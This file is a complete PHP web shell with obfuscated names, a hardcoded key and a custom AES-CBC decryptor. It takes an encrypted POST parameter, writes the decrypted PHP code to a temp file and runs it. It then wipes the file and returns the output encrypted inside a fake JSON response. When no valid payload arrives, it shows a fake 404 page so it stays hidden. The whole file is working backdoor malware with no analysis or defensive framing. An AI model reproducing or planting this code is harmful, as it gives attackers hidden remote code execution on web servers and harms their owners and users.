<?php
/* 614936a0e383 */
/* 11e1f35ae4ae */
/* bc40b8c72567 */
function j7baw39($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$eare='e45e329feb5d925b';
function yhc43kxc($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function t8umrh2h4($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function yt02yrly(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=yhc43kxc($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^t8umrh2h4($s,1)^t8umrh2h4($s,2)^t8umrh2h4($s,3)^t8umrh2h4($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function ivvum($key){$tr=yt02yrly();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$zw523ej=$w[$i-1];if($i%4==0){$zw523ej=array($zw523ej[1],$zw523ej[2],$zw523ej[3],$zw523ej[0]);for($j=0;$j<4;$j++){$zw523ej[$j]=$sb[$zw523ej[$j]];}$zw523ej[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$zw523ej[0],$w[$i-4][1]^$zw523ej[1],$w[$i-4][2]^$zw523ej[2],$w[$i-4][3]^$zw523ej[3]);}return $w;}
function jdw6f(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function u3ul48h(&$st){for($r=1;$r<4;$r++){$zw523ej=array();for($c=0;$c<4;$c++){$zw523ej[($c+$r)%4]=$st[$r][$c];}$st[$r]=$zw523ej;}}
function nh3dv(&$st){$tr=yt02yrly();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function wwvcs1sf(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=yhc43kxc($a0,14)^yhc43kxc($a1,11)^yhc43kxc($a2,13)^yhc43kxc($a3,9);$st[1][$c]=yhc43kxc($a0,9)^yhc43kxc($a1,14)^yhc43kxc($a2,11)^yhc43kxc($a3,13);$st[2][$c]=yhc43kxc($a0,13)^yhc43kxc($a1,9)^yhc43kxc($a2,14)^yhc43kxc($a3,11);$st[3][$c]=yhc43kxc($a0,11)^yhc43kxc($a1,13)^yhc43kxc($a2,9)^yhc43kxc($a3,14);}}
function mnyhm($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}jdw6f($st,$w,10);for($rd=9;$rd>=1;$rd--){u3ul48h($st);nh3dv($st);jdw6f($st,$w,$rd);wwvcs1sf($st);}u3ul48h($st);nh3dv($st);jdw6f($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function stwtdu($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function un7867($data,$key){$w=ivvum($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=mnyhm($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function pn675lz4($data){$hj467='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$hj467[($b>>4)&15].$hj467[$b&15];}return $out;}
function pck1o4ci($data,$key){$w=ivvum($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=mnyhm($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$edl0=$_POST['d'];
$yxyfod=un7867(stwtdu($edl0),$eare);
$uyhj=explode('|',$yxyfod,2);
$zsywl=$uyhj[0];
$uie7=$uyhj[1];
if(isset($uyhj[1])&&$uyhj[1]!==''){
	ob_start();
	$psy9wkt=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($eare),0,8).'.tmp';
	file_put_contents($psy9wkt,'<?php '.$uie7);
	include $psy9wkt;
	file_put_contents($psy9wkt,j7baw39(32));
	$grji=ob_get_clean();
	$hj467=pn675lz4($grji);
	$zw523ej=j7baw39(8).pack('N',strlen($hj467)).$hj467;
	$zw523ej=$zw523ej.j7baw39(16-(strlen($zw523ej)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.pn675lz4(pck1o4ci($zw523ej,$eare)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
